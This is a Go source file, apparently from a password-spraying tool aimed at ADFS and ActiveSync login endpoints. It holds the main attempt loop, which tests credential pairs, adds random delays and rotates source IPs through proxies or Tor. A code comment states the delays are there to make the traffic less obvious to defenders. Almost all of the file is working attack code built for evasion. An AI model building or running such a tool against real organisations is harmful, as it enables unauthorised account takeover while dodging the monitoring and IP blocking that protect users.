package main

import (
	"math/rand"
	"net/url"
	"time"
)

// sprayer.go holds the shared run state and the main attempt loop. The
// endpoint-specific detection logic lives in adfs.go and activesync.go.

// Sprayer carries everything a run needs: configuration, the resolved target
// endpoint, the proxy pool, the optional Tor controller and the current
// source-IP / proxy selection.
type Sprayer struct {
	cfg           *Config
	authURL       string // ADFS login URL, or activeSyncURL
	useActiveSync bool   // true when authURL is the ActiveSync endpoint

	proxyList []string       // proxy URLs from -pl (may be empty)
	tor       *TorController // nil unless -tp was given

	currentProxy *url.URL // proxy currently in use (nil = direct)
	currentIP    string   // best-known source IP, for the log ("" = direct/unknown)
}

// newSprayer wires up a Sprayer and performs the initial Tor rotation (if any)
// so the first attempt already runs from a fresh circuit.
func newSprayer(cfg *Config, authURL string, proxyList []string, tor *TorController) *Sprayer {
	s := &Sprayer{
		cfg:           cfg,
		authURL:       authURL,
		useActiveSync: authURL == activeSyncURL,
		proxyList:     proxyList,
		tor:           tor,
	}
	if tor != nil {
		s.currentProxy = tor.socksProxyURL()
		printTor("Changing IP address")
		if ip, err := tor.RotateIP(); err != nil {
			printError("Could not get Tor IP: %v", err)
		} else {
			s.currentIP = ip
			printTor("New IP address: %s", ip)
		}
	}
	return s
}

// Run tests every pair in order, waiting a random delay before each attempt and
// rotating the IP every NumberRequestsPerIP attempts. A user already found with
// valid credentials is skipped for the rest of the run.
func (s *Sprayer) Run(pairs []Credential) {
	total := len(pairs)
	counter := 0
	foundUsers := map[string]struct{}{}

	for _, cred := range pairs {
		if _, done := foundUsers[cred.User]; done {
			continue // already have a valid password for this user
		}
		counter++

		s.rotateIfNeeded(counter, total)

		// Random delay makes the request pattern less obvious to defenders.
		delay := s.cfg.MinTime
		if s.cfg.MaxTime > s.cfg.MinTime {
			delay = s.cfg.MinTime + rand.Intn(s.cfg.MaxTime-s.cfg.MinTime+1)
		}
		printPlain("[%d/%d] %s - Waiting time:   %d seconds", counter, total, now(), delay)
		time.Sleep(time.Duration(delay) * time.Second)

		correct := s.attempt(cred, counter, total)
		if correct {
			foundUsers[cred.User] = struct{}{}
			if s.cfg.StopOnSuccess {
				printSuccess("[+] %s - Found correct credentials - Stopping", now())
				return
			}
		}
	}
}

// rotateIfNeeded updates the proxy / Tor circuit every NumberRequestsPerIP
// attempts, mirroring the original tool's cadence.
func (s *Sprayer) rotateIfNeeded(counter, total int) {
	if s.cfg.NumberRequestsPerIP <= 0 || counter%s.cfg.NumberRequestsPerIP != 0 {
		return
	}
	if len(s.proxyList) > 0 {
		raw := s.proxyList[counter%len(s.proxyList)]
		if u, err := url.Parse(raw); err == nil {
			s.currentProxy = u
		} else {
			printError("Invalid proxy %q: %v", raw, err)
		}
	}
	if s.tor != nil {
		if ip, err := s.tor.RotateIP(); err != nil {
			printError("Could not rotate Tor IP: %v", err)
		} else {
			s.currentIP = ip
			printTor("[%d/%d] %s - New IP address: %s", counter, total, now(), ip)
		}
	}
}

// attempt dispatches one credential to the correct endpoint checker and returns
// whether the credentials were valid.
func (s *Sprayer) attempt(cred Credential, counter, total int) bool {
	if s.useActiveSync {
		return s.checkActiveSync(cred, counter, total)
	}
	return s.checkADFS(cred, counter, total, 0)
}
